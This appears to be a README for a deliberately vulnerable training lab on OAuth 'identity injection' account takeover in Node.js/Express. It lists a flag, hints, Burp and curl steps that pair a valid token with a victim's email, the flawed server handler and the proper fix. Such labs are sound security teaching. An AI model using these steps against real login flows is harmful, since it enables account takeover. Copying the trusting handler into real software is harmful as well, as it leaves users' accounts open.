# Account Takeover — Easy (OAuth Identity Injection)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Easy — the server trusts a client-reported email instead of the token's real owner

## Real-World Context

Matches a real disclosed "Identity Injection" bug bounty writeup almost exactly: the researcher intercepted an OAuth profile-completion request and simply edited the `email` field to a victim's address, landing on the victim's account instantly — no password, no confirmation.

## Objective

Authenticate as yourself, then claim to be `victim@company.com` when completing login.

Flag: `FLAG{identity_injection_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 9001
```
Visit: `http://localhost:9001/login`

## Tools to Use

- **Burp Suite Repeater** — go through the flow once normally, capture the `/complete-login` POST, then edit the `email` field and resend.
- **curl** — the whole chain is two simple requests.

## Hints

1. Sign in normally and trace the flow: `/oauth/authorize` gives you a real `access_token` for whatever identity you authenticate as.
2. That token gets POSTed to `/complete-login` along with an `email` field. Where does that email value actually come from — the token, or the request?
3. Try submitting your own real, valid token alongside a different email address.

## Curl Hints

```bash
# Authenticate as yourself, capture your real token from the redirect:
curl -s -i "http://localhost:9001/oauth/authorize?identity=attacker@evil.com" | grep -i location

# Complete login, but lie about the email:
curl -c cookies.txt -X POST http://localhost:9001/complete-login \
  -d "access_token=<your real token>&email=victim@company.com"

curl -b cookies.txt http://localhost:9001/dashboard
```

## What's Actually Happening

```js
app.post('/complete-login', (req, res) => {
  const { access_token, email } = req.body || {};
  if (!validTokens[access_token]) return res.status(401)...;
  // 🚨 never checks: does validTokens[access_token] === email?
  sessions[sid] = email;
});
```
The token is real and valid — just not for the identity being claimed. Real fix: never trust an identity field from the client during OAuth completion. The server should independently call the provider's own userinfo endpoint using the access token itself, and use whatever identity THAT returns — the client should have no way to influence which account gets logged into.
